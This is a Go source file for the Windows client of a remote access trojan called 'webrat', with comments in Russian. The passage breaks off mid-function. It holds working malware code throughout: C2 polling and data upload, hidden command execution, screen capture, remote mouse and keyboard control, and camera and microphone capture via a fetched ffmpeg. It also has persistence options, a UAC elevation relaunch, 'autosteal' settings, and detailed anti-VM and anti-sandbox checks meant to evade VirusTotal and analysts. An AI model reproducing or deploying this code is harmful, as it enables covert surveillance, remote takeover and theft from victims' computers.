//go:build windows

package main

import (
	"bytes"
	"context"
	"crypto/md5"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"image"
	"image/jpeg"
	"io"
	"mime/multipart"
	"net"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
	"unsafe"
)

// ---- инжектится из server.js через -ldflags -X ----

var (
	c2        = "http://127.0.0.1:3000"
	key       = "123"
	owner     = ""
	tag       = "default"
	build     = "build_001"
	admin     = "0"
	startup   = "0"
	runKey    = "0"
	schtask   = "0"
	taskName  = "webrat"
	wd        = "0"
	wdName    = "webrat_wd"
	copyOn    = "0"
	copyDir   = "%APPDATA%"
	copyName  = "webrat.exe"
	vm        = "1"
	autosteal = "0"
	conn      = "0"
	newconn   = "0"
	shot      = "0"
	sys       = "0"
	webhook   = ""
)

const (
	maxWidth  = 1920
	pollEvery = 1500 * time.Millisecond
	ffmpegURL = "https://github.com/eugeneware/ffmpeg-static/releases/latest/download/ffmpeg-win32-x64"
)

var (
	httpc    = &http.Client{Timeout: 40 * time.Second}
	ffClient = &http.Client{Timeout: 6 * time.Minute}

	user32   = syscall.NewLazyDLL("user32.dll")
	gdi32    = syscall.NewLazyDLL("gdi32.dll")
	kernel32 = syscall.NewLazyDLL("kernel32.dll")

	procSetCursorPos         = user32.NewProc("SetCursorPos")
	procMouseEvent           = user32.NewProc("mouse_event")
	procKeybdEvent           = user32.NewProc("keybd_event")
	procVkKeyScanW           = user32.NewProc("VkKeyScanW")
	procGetDC                = user32.NewProc("GetDC")
	procReleaseDC            = user32.NewProc("ReleaseDC")
	procGetSystemMetrics     = user32.NewProc("GetSystemMetrics")
	procSetProcessDPIAware   = user32.NewProc("SetProcessDPIAware")
	procMessageBoxW          = user32.NewProc("MessageBoxW")
	procFindWindowW          = user32.NewProc("FindWindowW")
	procFindWindowExW        = user32.NewProc("FindWindowExW")
	procShowWindow           = user32.NewProc("ShowWindow")
	procIsWindowVisible      = user32.NewProc("IsWindowVisible")
	procSendMessageW         = user32.NewProc("SendMessageW")
	procSystemParametersInfo = user32.NewProc("SystemParametersInfoW")
	procCreateCompatibleDC   = gdi32.NewProc("CreateCompatibleDC")
	procCreateCompatibleBmp  = gdi32.NewProc("CreateCompatibleBitmap")
	procSelectObject         = gdi32.NewProc("SelectObject")
	procSetStretchBltMode    = gdi32.NewProc("SetStretchBltMode")
	procStretchBlt           = gdi32.NewProc("StretchBlt")
	procGetDIBits            = gdi32.NewProc("GetDIBits")
	procDeleteObject         = gdi32.NewProc("DeleteObject")
	procDeleteDC             = gdi32.NewProc("DeleteDC")
	procCreateMutexW         = kernel32.NewProc("CreateMutexW")
	procGetTickCount64       = kernel32.NewProc("GetTickCount64")
	procGlobalMemoryStatusEx = kernel32.NewProc("GlobalMemoryStatusEx")
	procCloseHandle          = kernel32.NewProc("CloseHandle")

	mutexHandle uintptr
	mutexName   string
	idMu        sync.RWMutex
	agentID     string
	streamOn    atomic.Bool
	activeC2    atomic.Value

	camMu  sync.Mutex
	camCmd *exec.Cmd
	micMu  sync.Mutex
	micCmd *exec.Cmd

	// 0 — нет, 1 — качается, 2 — готов, 3 — ошибка
	ffState atomic.Int32
	ffOnce  sync.Once

	stealMu sync.Mutex
)

type cmd struct {
	Cid  string `json:"cid"`
	Type string `json:"type"`
	Arg  string `json:"arg"`
	Data string `json:"data"`
}

type inputEvt struct {
	Type string  `json:"type"`
	X    float64 `json:"x"`
	Y    float64 `json:"y"`
	Key  string  `json:"key"`
	Text string  `json:"text"`
}

type bitmapHeader struct {
	Size          uint32
	Width         int32
	Height        int32
	Planes        uint16
	BitCount      uint16
	Compression   uint32
	SizeImage     uint32
	XPelsPerMeter int32
	YPelsPerMeter int32
	ClrUsed       uint32
	ClrImportant  uint32
}

type bitmapInfo struct {
	header bitmapHeader
	colors [3]uint32
}

type memStatus struct {
	Length               uint32
	MemoryLoad           uint32
	TotalPhys            uint64
	AvailPhys            uint64
	TotalPageFile        uint64
	AvailPageFile        uint64
	TotalVirtual         uint64
	AvailVirtual         uint64
	AvailExtendedVirtual uint64
}

// ---- id ----

func getID() string {
	idMu.RLock()
	defer idMu.RUnlock()
	return agentID
}

func setID(s string) {
	idMu.Lock()
	agentID = s
	idMu.Unlock()
}

func machineID() string {
	guid := ""
	if out, err := hiddenCmd("reg", "query", `HKLM\SOFTWARE\Microsoft\Cryptography`, "/v", "MachineGuid").Output(); err == nil {
		f := strings.Fields(string(out))
		if len(f) > 0 {
			guid = f[len(f)-1]
		}
	}
	h, _ := os.Hostname()
	sum := md5.Sum([]byte(h + "|" + os.Getenv("USERNAME") + "|" + guid))
	return hex.EncodeToString(sum[:8])
}

// ---- http ----

func netLog(msg string) {
	dir := filepath.Join(os.TempDir(), "webrat")
	if os.MkdirAll(dir, 0o755) != nil {
		return
	}
	p := filepath.Join(dir, "net.log")
	if st, err := os.Stat(p); err == nil && st.Size() > 262144 {
		os.Remove(p)
	}
	f, err := os.OpenFile(p, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o644)
	if err != nil {
		return
	}
	defer f.Close()
	fmt.Fprintf(f, "%s %s\n", time.Now().Format("2006-01-02 15:04:05"), msg)
}

// https первым, http запасным: битый сертификат или закрытый 443
// больше не убивают клиента, он просто уходит на второй адрес
func c2Bases() []string {
	base := strings.TrimRight(c2, "/")
	list := []string{base}
	if strings.HasPrefix(base, "https://") {
		list = append(list, "http://"+strings.TrimPrefix(base, "https://"))
	} else {
		list = append(list, "https://"+strings.TrimPrefix(base, "http://"))
	}
	if v, ok := activeC2.Load().(string); ok && v != "" {
		for i, u := range list {
			if u == v {
				list[0], list[i] = list[i], list[0]
				break
			}
		}
	}
	return list
}

func post(p string, body any) (*http.Response, []byte, error) {
	b, err := json.Marshal(body)
	if err != nil {
		return nil, nil, err
	}
	var lastErr error
	for _, base := range c2Bases() {
		req, err := http.NewRequest("POST", base+p, bytes.NewReader(b))
		if err != nil {
			return nil, nil, err
		}
		req.Header.Set("content-type", "application/json")
		req.Header.Set("x-key", key)
		res, err := httpc.Do(req)
		if err != nil {
			lastErr = err
			netLog("POST " + base + p + " -> " + err.Error())
			continue
		}
		data, _ := io.ReadAll(res.Body)
		res.Body.Close()
		activeC2.Store(base)
		return res, data, nil
	}
	return nil, nil, lastErr
}

func postRaw(p string, data []byte, hdr map[string]string) {
	if len(data) == 0 {
		return
	}
	for _, base := range c2Bases() {
		req, err := http.NewRequest("POST", base+p, bytes.NewReader(data))
		if err != nil {
			return
		}
		req.Header.Set("content-type", "application/octet-stream")
		req.Header.Set("x-key", key)
		for k, v := range hdr {
			req.Header.Set(k, v)
		}
		res, err := httpc.Do(req)
		if err == nil {
			res.Body.Close()
			activeC2.Store(base)
			return
		}
		netLog("RAW " + base + p + " -> " + err.Error())
	}
}

func jsonStr(v any) string {
	b, err := json.Marshal(v)
	if err != nil {
		return "[]"
	}
	return string(b)
}

// ---- система ----

func hiddenCmd(name string, args ...string) *exec.Cmd {
	cc := exec.Command(name, args...)
	cc.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	return cc
}

func hiddenOut(timeout time.Duration, name string, args ...string) (string, bool) {
	ctx, cancel := context.WithTimeout(context.Background(), timeout)
	defer cancel()
	cc := exec.CommandContext(ctx, name, args...)
	cc.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	out, err := cc.Output()
	if err != nil {
		return "", false
	}
	return string(out), true
}

func regQuery(key string) (string, bool) {
	return hiddenOut(4*time.Second, "reg", "query", key)
}

func regValue(key, name string) string {
	out, ok := hiddenOut(4*time.Second, "reg", "query", key, "/v", name)
	if !ok {
		return ""
	}
	for _, line := range strings.Split(out, "\n") {
		i := strings.Index(line, "REG_SZ")
		if i < 0 {
			i = strings.Index(line, "REG_EXPAND_SZ")
			if i < 0 {
				continue
			}
			i += len("REG_EXPAND_SZ")
		} else {
			i += len("REG_SZ")
		}
		return strings.TrimSpace(line[i:])
	}
	return ""
}

func run(c string) string {
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()
	cc := exec.CommandContext(ctx, "cmd", "/c", c)
	cc.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	out, err := cc.CombinedOutput()
	s := strings.TrimSpace(string(out))
	if s == "" && err != nil {
		s = err.Error()
	}
	if s == "" {
		s = "(пусто)"
	}
	if len(s) > 4*1024*1024 {
		s = s[:4*1024*1024]
	}
	return s
}

func screen() (int, int) {
	w, _, _ := procGetSystemMetrics.Call(0)
	h, _, _ := procGetSystemMetrics.Call(1)
	return int(w), int(h)
}

func grab(div int) ([]byte, error) {
	sw, sh := screen()
	if sw <= 0 || sh <= 0 {
		return nil, fmt.Errorf("экран не определён")
	}
	if div < 1 {
		div = 1
	}
	w, h := sw/div, sh/div
	if w < 8 || h < 8 {
		return nil, fmt.Errorf("слишком мало")
	}
	if w > maxWidth {
		h = h * maxWidth / w
		w = maxWidth
	}

	hdc, _, _ := procGetDC.Call(0)
	if hdc == 0 {
		return nil, fmt.Errorf("нет dc")
	}
	defer procReleaseDC.Call(0, hdc)

	mdc, _, _ := procCreateCompatibleDC.Call(hdc)
	if mdc == 0 {
		return nil, fmt.Errorf("нет mdc")
	}
	defer procDeleteDC.Call(mdc)

	bmp, _, _ := procCreateCompatibleBmp.Call(hdc, uintptr(w), uintptr(h))
	if bmp == 0 {
		return nil, fmt.Errorf("нет bmp")
	}
	defer procDeleteObject.Call(bmp)

	procSelectObject.Call(mdc, bmp)
	procSetStretchBltMode.Call(mdc, 4)
	procStretchBlt.Call(mdc, 0, 0, uintptr(w), uintptr(h), hdc, 0, 0, uintptr(sw), uintptr(sh), 0x00CC0020)

	bi := bitmapInfo{header: bitmapHeader{
		Width: int32(w), Height: -int32(h), Planes: 1, BitCount: 32,
	}}
	bi.header.Size = uint32(unsafe.Sizeof(bi.header))

	buf := make([]byte, w*h*4)
	procGetDIBits.Call(mdc, bmp, 0, uintptr(h),
		uintptr(unsafe.Pointer(&buf[0])), uintptr(unsafe.Pointer(&bi)), 0)

	for i := 0; i+3 < len(buf); i += 4 {
		buf[i], buf[i+2] = buf[i+2], buf[i]
		buf[i+3] = 255
	}

	img := &image.RGBA{Pix: buf, Stride: w * 4, Rect: image.Rect(0, 0, w, h)}
	var out bytes.Buffer
	if err := jpeg.Encode(&out, img, &jpeg.Options{Quality: 70}); err != nil {
		return nil, err
	}
	return out.Bytes(), nil
}

// ---- ввод ----

func moveTo(x, y int) { procSetCursorPos.Call(uintptr(x), uintptr(y)) }

func mouseBtn(right bool) (uintptr, uintptr) {
	if right {
		return 0x0008, 0x0010
	}
	return 0x0002, 0x0004
}

func clickAt(x, y int, right bool) {
	moveTo(x, y)
	down, up := mouseBtn(right)
	procMouseEvent.Call(down, 0, 0, 0, 0)
	procMouseEvent.Call(up, 0, 0, 0, 0)
}

func pressAt(x, y int, down bool) {
	moveTo(x, y)
	procMouseEvent.Call(0x0002, 0, 0, 0, 0)
	if !down {
		procMouseEvent.Call(0x0004, 0, 0, 0, 0)
	}
}

var vk = map[string]uintptr{
	"Enter": 0x0D, "Backspace": 0x08, "Tab": 0x09, "Escape": 0x1B, " ": 0x20,
	"ArrowLeft": 0x25, "ArrowUp": 0x26, "ArrowRight": 0x27, "ArrowDown": 0x28,
	"Delete": 0x2E, "Home": 0x24, "End": 0x23, "PageUp": 0x21, "PageDown": 0x22,
	"Shift": 0x10, "Control": 0x11, "Alt": 0x12, "Meta": 0x5B,
}

func keyPress(name string) {
	code, ok := vk[name]
	if !ok {
		r := []rune(name)
		if len(r) != 1 {
			return
		}
		v, _, _ := procVkKeyScanW.Call(uintptr(r[0]))
		if v == 0xFFFF {
			return
		}
		code = uintptr(byte(v))
	}
	procKeybdEvent.Call(code, 0, 0, 0)
	procKeybdEvent.Call(code, 0, 2, 0)
}

func typeText(s string) {
	for _, r := range s {
		v, _, _ := procVkKeyScanW.Call(uintptr(r))
		if v == 0xFFFF {
			continue
		}
		code := uintptr(byte(v))
		shift := byte(v>>8)&1 == 1
		if shift {
			procKeybdEvent.Call(0x10, 0, 0, 0)
		}
		procKeybdEvent.Call(code, 0, 0, 0)
		procKeybdEvent.Call(code, 0, 2, 0)
		if shift {
			procKeybdEvent.Call(0x10, 0, 2, 0)
		}
	}
}

// ======================================================================
//  АНТИ ВИРТУАЛ
//  strong (4) — SMBIOS, BIOS, модель железа, диск, гостевые службы и
//  дополнения, процессы дополнений, windows sandbox, отсутствие мыши,
//  HID-устройств и монитора.
//  weak (1) — мало ядер, мало памяти, hypervisor-бит, MAC гостевого OUI.
//  Нет ни клавиатуры, ни мыши — выход без подсчёта: так живут только
//  серверные песочницы вроде вирус тотала.
//  Вердикт: нет ввода ИЛИ strong >= 2 ИЛИ (strong >= 1 И сумма >= 6).
//  Причина — в %TEMP%\webrat\vm.log.
// ======================================================================

const (
	vmStrongWeight = 4
	vmThreshold    = 6
)

type vmProbe struct {
	strong    int
	weak      int
	inputless bool
	seen      map[string]bool
	log       []string
}

func (p *vmProbe) hit(class string, strong bool, format string, a ...any) {
	if p.seen == nil {
		p.seen = map[string]bool{}
	}
	if p.seen[class] {
		return
	}
	p.seen[class] = true
	if strong {
		p.strong += vmStrongWeight
	} else {
		p.weak++
	}
	p.log = append(p.log, fmt.Sprintf(format, a...))
}

var vmProcs = []string{
	"vboxservice.exe", "vboxtray.exe", "vboxcontrol.exe", "vboxclient.exe",
	"vmtoolsd.exe", "vmwaretray.exe", "vmwareuser.exe", "vmacthlp.exe",
	"qemu-ga.exe", "xenservice.exe", "xensvc.exe",
	"prl_tools.exe", "prl_cc.exe", "prl_disp.exe",
	"vmsrvc.exe", "vmusrvc.exe", "vmicheartbeat.exe", "sbiessvc.exe",
}

var vmSandboxProcs = []string{"windowsandbox.exe", "wsandboxclient.exe"}

var vmGuestKeys = []string{
	`HKLM\SOFTWARE\Oracle\VirtualBox Guest Additions`,
	`HKLM\SOFTWARE\VMware, Inc.\VMware Tools`,
	`HKLM\SYSTEM\CurrentControlSet\Services\VBoxGuest`,
	`HKLM\SYSTEM\CurrentControlSet\Services\VBoxMouse`,
	`HKLM\SYSTEM\CurrentControlSet\Services\VBoxService`,
	`HKLM\SYSTEM\CurrentControlSet\Services\VBoxSF`,
	`HKLM\SYSTEM\CurrentControlSet\Services\VMTools`,
	`HKLM\SYSTEM\CurrentControlSet\Services\vmhgfs`,
	`HKLM\SYSTEM\CurrentControlSet\Services\vioscsi`,
	`HKLM\SYSTEM\CurrentControlSet\Services\viostor`,
	`HKLM\SYSTEM\CurrentControlSet\Services\netkvm`,
	`HKLM\SYSTEM\CurrentControlSet\Services\QEMU-GA`,
	`HKLM\SYSTEM\CurrentControlSet\Services\prl_tools`,
	`HKLM\SYSTEM\CurrentControlSet\Services\xen`,
}

var vmWeakKeys = []string{
	`HKLM\SYSTEM\CurrentControlSet\Services\vmci`,
	`HKLM\SYSTEM\CurrentControlSet\Services\VMUSBArbService`,
}

var vmRegKeys = []string{
	`HKLM\HARDWARE\DESCRIPTION\System\BIOS`,
	`HKLM\SYSTEM\CurrentControlSet\Services\Disk\Enum`,
	`HKLM\HARDWARE\DEVICEMAP\Scsi\Scsi Port 0\Scsi Bus 0\Target Id 0\Logical Unit Id 0`,
	`HKLM\SYSTEM\CurrentControlSet\Control\SystemInformation`,
}

var vmWords = []string{
	"vbox", "virtualbox", "innotek", "vmware", "qemu", "xen", "bochs", "parallels",
	"virtual machine", "virtual platform", "virtual disk", "virtual hd",
	"virtio", "red hat", "kvm", "hyper-v",
}

var vmGpuWords = []string{
	"vboxsvga", "vboxvga", "virtualbox", "vmware svga", "vmware 3d",
	"qxl", "virtio", "hyper-v video",
}

var vmMacPrefixes = []string{
	"080027", "000C29", "005056", "000569", "001C14",
	"525400", "00163E", "00155D", "0003FF", "001C42",
}

var vmScript = `
$c = Get-CimInstance Win32_ComputerSystem
"CS|" + $c.Manufacturer + "|" + $c.Model + "|" + $c.HypervisorPresent + "|" + $c.TotalPhysicalMemory
$b = Get-CimInstance Win32_BIOS
"BIOS|" + $b.Manufacturer + "|" + $b.SerialNumber + "|" + $b.Version
$bb = Get-CimInstance Win32_BaseBoard
"BB|" + $bb.Manufacturer + "|" + $bb.Product
Get-CimInstance Win32_DiskDrive | ForEach-Object { "DISK|" + $_.Model }
Get-CimInstance Win32_VideoController | ForEach-Object { "GPU|" + $_.Name }
$p = Get-CimInstance Win32_Processor | Select-Object -First 1
"CPU|" + $p.Name + "|" + $p.NumberOfCores
Get-CimInstance Win32_NetworkAdapterConfiguration -Filter "IPEnabled=True" | ForEach-Object { "MAC|" + $_.MACAddress }
`

func vmWord(s string) string {
	l := strings.ToLower(s)
	for _, w := range vmWords {
		if strings.Contains(l, w) {
			return w
		}
	}
	return ""
}

func vmGpuWord(s string) string {
	l := strings.ToLower(s)
	for _, w := range vmGpuWords {
		if strings.Contains(l, w) {
			return w
		}
	}
	return ""
}

func vmMac(s string) string {
	u := strings.ToUpper(strings.NewReplacer(":", "", "-", "", " ", "").Replace(s))
	for _, p := range vmMacPrefixes {
		if strings.HasPrefix(u, p) {
			return p
		}
	}
	return ""
}

type inputInfo struct {
	keyboards int
	mice      int
	monitors  int
	hid       int
	ok        bool
}

var (
	ioOnce  sync.Once
	ioCache inputInfo
)

func regSubkeys(path string) int {
	out, ok := hiddenOut(5*time.Second, "reg", "query", path)
	if !ok {
		return 0
	}
	n := 0
	for _, l := range strings.Split(out, "\n") {
		if strings.HasPrefix(strings.TrimSpace(l), "HKEY_") {
			n++
		}
	}
	return n
}

// сколько клавиатур, мышей, мониторов и HID-устройств видит система.
// у живой машины всегда есть хотя бы что-то из этого, у песочницы — нет
func inputDevicesRaw() inputInfo {
	var in inputInfo
	ps := `$k=@(Get-CimInstance Win32_Keyboard -EA SilentlyContinue).Count;` +
		`$m=@(Get-CimInstance Win32_PointingDevice -EA SilentlyContinue).Count;` +
		`$d=@(Get-CimInstance Win32_DesktopMonitor -EA SilentlyContinue).Count;` +
		`$h=0;$p=0;` +
		`try{ $h=@(Get-PnpDevice -Class HIDClass -Status OK -EA Stop).Count; $p=1 }catch{};` +
		`"IO|$k|$m|$d|$h|$p"`
	out, ok := hiddenOut(20*time.Second, "powershell", "-NoProfile", "-NonInteractive", "-Command", ps)
	if ok {
		for _, line := range strings.Split(out, "\n") {
			line = strings.TrimSpace(line)
			if !strings.HasPrefix(line, "IO|") {
				continue
			}
			f := strings.Split(line, "|")
			if len(f) < 6 {
				continue
			}
			in.keyboards, _ = strconv.Atoi(f[1])
			in.mice, _ = strconv.Atoi(f[2])
			in.monitors, _ = strconv.Atoi(f[3])
			in.hid, _ = strconv.Atoi(f[4])
			if f[5] != "1" {
				in.hid = regSubkeys(`SYSTEM\CurrentControlSet\Enum\HID`)
			}
			in.ok = true
			break
		}
	}
	if !in.ok {
		// нет powershell или pnp — считаем по реестру, монитор не проверяем
		in.keyboards = regSubkeys(`SYSTEM\CurrentControlSet\Enum\ACPI\PNP0303`)
		in.mice = regSubkeys(`SYSTEM\CurrentControlSet\Enum\ACPI\PNP0F13`) + regSubkeys(`SYSTEM\CurrentControlSet\Enum\ACPI\PNP0F03`)
		in.hid = regSubkeys(`SYSTEM\CurrentControlSet\Enum\HID`)
		in.monitors = 1
		in.ok = true
	}
	return in
}

func inputDevices() inputInfo {
	ioOnce.Do(func() { ioCache = inputDevicesRaw() })
	return ioCache
}

func vmProbeRun() *vmProbe {
	p := &vmProbe{}

	for _, k := range vmRegKeys {
		out, ok := regQuery(k)
		if !ok {
			continue
		}
		if w := vmWord(out); w != "" {
			p.hit("reg:"+k, true, "реестр %s -> %q", k, w)
		}
	}

	for _, k := range vmGuestKeys {
		if _, ok := regQuery(k); ok {
			p.hit("key:"+k, true, "установлено: %s", k)
		}
	}
	for _, k := range vmWeakKeys {
		if _, ok := regQuery(k); ok {
			p.hit("wkey:"+k, false, "драйвер гипервизора: %s", k)
		}
	}

	if out, ok := hiddenOut(6*time.Second, "tasklist", "/nh", "/fo", "csv"); ok {
		l := strings.ToLower(out)
		for _, proc := range vmProcs {
			if strings.Contains(l, proc) {
				p.hit("proc", true, "процесс дополнений: %s", proc)
				break
			}
		}
		for _, proc := range vmSandboxProcs {
			if strings.Contains(l, proc) {
				p.hit("sandbox-proc", true, "процесс песочницы: %s", proc)
				break
			}
		}
	}

	if out, ok := hiddenOut(25*time.Second, "powershell", "-NoProfile", "-NonInteractive", "-Command", vmScript); ok {
		for _, line := range strings.Split(out, "\n") {
			line = strings.TrimSpace(line)
			if line == "" {
				continue
			}
			i := strings.Index(line, "|")
			if i <= 0 {
				continue
			}
			tag, rest := line[:i], line[i+1:]
			parts := strings.Split(rest, "|")
			switch tag {
			case "CS":
				if len(parts) >= 3 {
					if w := vmWord(parts[0] + " " + parts[1]); w != "" {
						p.hit("cs", true, "Win32_ComputerSystem %s/%s -> %q", parts[0], parts[1], w)
					}
					if strings.EqualFold(strings.TrimSpace(parts[2]), "true") {
						p.hit("hyperv", false, "hypervisor-бит в CPU")
					}
					if len(parts) >= 4 {
						if ram, err := strconv.ParseUint(strings.TrimSpace(parts[3]), 10, 64); err == nil && ram > 0 && ram < 2<<30 {
							p.hit("ram", false, "память меньше 2 гб (%d мб)", ram>>20)
						}
					}
				}
			case "BIOS":
				if w := vmWord(rest); w != "" {
					p.hit("bios", true, "Win32_BIOS -> %q", w)
				}
			case "BB":
				if w := vmWord(rest); w != "" {
					p.hit("bb", true, "Win32_BaseBoard -> %q", w)
				}
			case "DISK":
				if w := vmWord(rest); w != "" {
					p.hit("disk", true, "диск %q -> %q", rest, w)
				}
			case "GPU":
				if w := vmGpuWord(rest); w != "" {
					p.hit("gpu", true, "видеоадаптер %q -> %q", rest, w)
				}
			case "CPU":
				if w := vmWord(rest); w != "" {
					p.hit("cpu", true, "процессор %q -> %q", rest, w)
				}
				if len(parts) >= 2 {
					if cores, err := strconv.Atoi(strings.TrimSpace(parts[1])); err == nil && cores > 0 && cores <= 2 {
						p.hit("cores", false, "ядер не больше двух (%d)", cores)
					}
				}
			case "MAC":
				if pre := vmMac(rest); pre != "" {
					p.hit("mac", false, "MAC гостевого OUI %s", pre)
				}
			}
		}
	}

	if strings.HasPrefix(strings.ToLower(os.Getenv("USERNAME")), "wdagutilityaccount") {
		p.hit("wdag-user", true, "служебная учётка WDAGUtilityAccount")
	}
	if _, err := os.Stat(`C:\Users\WDAGUtilityAccount`); err == nil {
		p.hit("wdag-profile", true, "профиль C:\\Users\\WDAGUtilityAccount")
	}
	if h, _ := os.Hostname(); strings.HasPrefix(strings.ToLower(h), "sandbox") || strings.HasPrefix(strings.ToLower(h), "wdag") {
		p.hit("sandbox-host", true, "имя хоста %q", h)
	}

	if runtime.NumCPU() <= 2 {
		p.hit("cpus", false, "логических ядер не больше двух (%d)", runtime.NumCPU())
	}

	io := inputDevices()
	if io.ok {
		if io.keyboards == 0 && io.mice == 0 {
			p.hit("noinput", true, "нет ни клавиатуры, ни мыши — сервер вирус тотала")
			p.inputless = true
		} else if io.mice == 0 {
			p.hit("nomouse", true, "не найдено ни одной мыши")
		}
		if io.hid == 0 {
			p.hit("nohid", true, "нет ни одного HID-устройства")
		}
		if io.monitors == 0 {
			p.hit("nomonitor", true, "нет ни одного монитора, вывод headless")
		}
		if io.mice == 0 && io.monitors == 0 {
			p.inputless = true
		}
	}

	return p
}

func vmLogWrite(p *vmProbe, hit bool) {
	dir := filepath.Join(os.TempDir(), "webrat")
	if os.MkdirAll(dir, 0o755) != nil {
		return
	}
	verdict := "запуск продолжен"
	if hit {
		verdict = "выход: машина похожа на виртуалку"
	}
	body := "webrat vm-probe\nвердикт: " + verdict + "\n" +
		fmt.Sprintf("strong=%d weak=%d сумма=%d порог=%d\n\n", p.strong, p.weak, p.strong+p.weak, vmThreshold) +
		strings.Join(p.log, "\n") + "\n"
	os.WriteFile(filepath.Join(dir, "vm.log"), []byte(body), 0o644)
}

func vmHit() bool {
	p := vmProbeRun()
	hit := p.inputless || p.strong >= 2*vmStrongWeight || (p.strong >= vmStrongWeight && p.strong+p.weak >= vmThreshold)
	vmLogWrite(p, hit)
	return hit
}

// ---- песочницы вирустотала ----
var sbUsers = map[string]bool{
	"admin": true, "administrator": true, "user": true, "pc": true, "sandbox": true,
	"virus": true, "malware": true, "john": true, "test": true, "analyst": true,
	"sample": true, "wdagutilityaccount": true, "emily": true, "james": true, "guest": true,
}

var hexHostRe = regexp.MustCompile(`^[0-9a-f]{8,20}$`)
var sbHostRe = regexp.MustCompile(`^(sandbox|wdag|virus|malware|vps|cloud|test|win-|analys)`)

func procCount() (int, bool) {
	out, ok := hiddenOut(6*time.Second, "tasklist", "/nh", "/fo", "csv")
	if !ok {
		return 0, false
	}
	n := 0
	for _, l := range strings.Split(out, "\n") {
		if strings.TrimSpace(l) != "" {
			n++
		}
	}
	return n, true
}

func countSubkeys(key string) int {
	out, ok := hiddenOut(6*time.Second, "reg", "query", key)
	if !ok {
		return 0
	}
	n := 0
	for _, l := range strings.Split(out, "\n") {
		if strings.HasPrefix(strings.TrimSpace(l), "HKEY_") {
			n++
		}
	}
	return n
}

func dirCount(dir string) int {
	entries, err := os.ReadDir(dir)
	if err != nil {
		return 0
	}
	n := 0
	for _, e := range entries {
		if e.IsDir() {
			n++
		}
	}
	return n
}

// сколько всего установлено: программы из реестра плюс папки в Program Files.
// на машине вирустотала это единицы, у живого пк десятки
func installedApps() int {
	n := countSubkeys(`HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall`)
	n += countSubkeys(`HKLM\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall`)
	n += dirCount(`C:\Program Files`)
	n += dirCount(`C:\Program Files (x86)`)
	return n
}

// пустой пк — главная примета песочницы: почти нет установленных программ
// и мало процессов. хостинговый ip и драйверы виртуалки на хосте больше
// не тянут живой пк в песочницы
func sandboxFacts() (up int, procs int, apps int, vt bool) {
	t, _, _ := procGetTickCount64.Call()
	up = int(t / 1000)
	procs, _ = procCount()
	apps = installedApps()

	h, _ := os.Hostname()
	lh := strings.ToLower(h)
	lu := strings.ToLower(os.Getenv("USERNAME"))
	hex := hexHostRe.MatchString(lh)
	sb := !hex && sbHostRe.MatchString(lh)
	empty := apps < 15 && procs > 0 && procs < 45

	score := 0
	if hex {
		score += 4
	}
	if sb {
		score += 3
	}
	if empty {
		score += 4
	}
	if lu == "wdagutilityaccount" {
		score += 4
	}
	if sbUsers[lu] {
		score++
	}
	if up < 120 {
		score += 2
	} else if up < 900 {
		score++
	}
	if procs > 0 && procs < 40 {
		score++
	}
	if apps > 0 && apps < 40 {
		score++
	}

	io := inputDevices()
	if io.ok {
		if io.keyboards == 0 && io.mice == 0 {
			score += 6
		}
		if io.monitors == 0 {
			score += 3
		}
		if io.hid == 0 {
			score += 2
		}
	}

	switch {
	case hex && score >= 4,
		sb && score >= 4,
		empty,
		lu == "wdagutilityaccount",
		score >= 9:
		vt = true
	}
	if io.ok && io.keyboards == 0 && io.mice == 0 {
		vt = true
	}
	return up, procs, apps, vt
}

// ---- права и запуск ----

func isAdmin() bool {
	if err := hiddenCmd("fltmc").Run(); err == nil {
		return true
	}
	return false
}

func msgBox(title, text string) {
	t, _ := syscall.UTF16PtrFromString(text)
	c, _ := syscall.UTF16PtrFromString(title)
	procMessageBoxW.Call(0, uintptr(unsafe.Pointer(t)), uintptr(unsafe.Pointer(c)), 0x10|0x4000|0x40000)
}

func relaunchElevated() bool {
	self, err := os.Executable()
	if err != nil {
		return false
	}
	ps := fmt.Sprintf(`Start-Process -FilePath '%s' -ArgumentList '-elev' -Verb RunAs`, strings.ReplaceAll(self, "'", "''"))
	if err := hiddenCmd("powershell", "-NoProfile", "-Command", ps).Run(); err != nil {
		return false
	}
	return true
}

// мьютекс привязан к машине, а не к пути: копия себя, перезапуск через UAC
// и автозапуск борются за одно имя, поэтому второй процесс выходит
func instanceMutex() string {
	if mutexName == "" {
		mutexName = `Local\webrat_single_` + machineID()
	}
	return mutexName
}

// acquireLock ждёт освобождения до wait: копия и UAC-перезапуск стартуют,
// пока предыдущий процесс ещё жив, и без ожидания выходили бы сразу
func acquireLock(wait time.Duration) bool {
	name, _ := syscall.UTF16PtrFromString(instanceMutex())
	deadline := time.Now().Add(wait)
	for {
		m, _, err := procCreateMutexW.Call(0, 0, uintptr(unsafe.Pointer(name)))
		if m == 0 {
			return true
		}
		if e, ok := err.(syscall.Errno); ok && e == 183 {
			procCloseHandle.Call(m)
			if time.Now().After(deadline) {
				return false
			}
			time.Sleep(250 * time.Millisecond)
			continue
		}
		mutexHandle = m
		return true
	}
}

// ---- пути ----

var envRe = regexp.MustCompile(`%([^%]+)%`)

func getenv(name string) string {
	if v, ok := os.LookupEnv(name); ok && v != "" {
		return v
	}
	for _, k := range []string{"TEMP", "TMP", "APPDATA", "LOCALAPPDATA", "USERPROFILE", "PROGRAMDATA", "PUBLIC", "SystemDrive", "SystemRoot"} {
		if strings.EqualFold(k, name) {
			if v, ok := os.LookupEnv(k); ok {
				return v
			}
		}
	}
	return ""
}

func expand(s string) string {
	out := envRe.ReplaceAllStringFunc(s, func(m string) string {
		if v := getenv(strings.Trim(m, "%")); v != "" {
			return v
		}
		return m
	})
	return os.Expand(out, getenv)
}

func baseDir() string {
	for _, v := range []string{"LOCALAPPDATA", "APPDATA", "USERPROFILE"} {
		if p := os.Getenv(v); p != "" {
			return p
		}
	}
	return os.TempDir()
}

func absDir(dir string) string {
	dir = strings.TrimSpace(dir)
	if dir == "" {
		return ""
	}
	if !filepath.IsAbs(dir) {
		dir = filepath.Join(baseDir(), dir)
	}
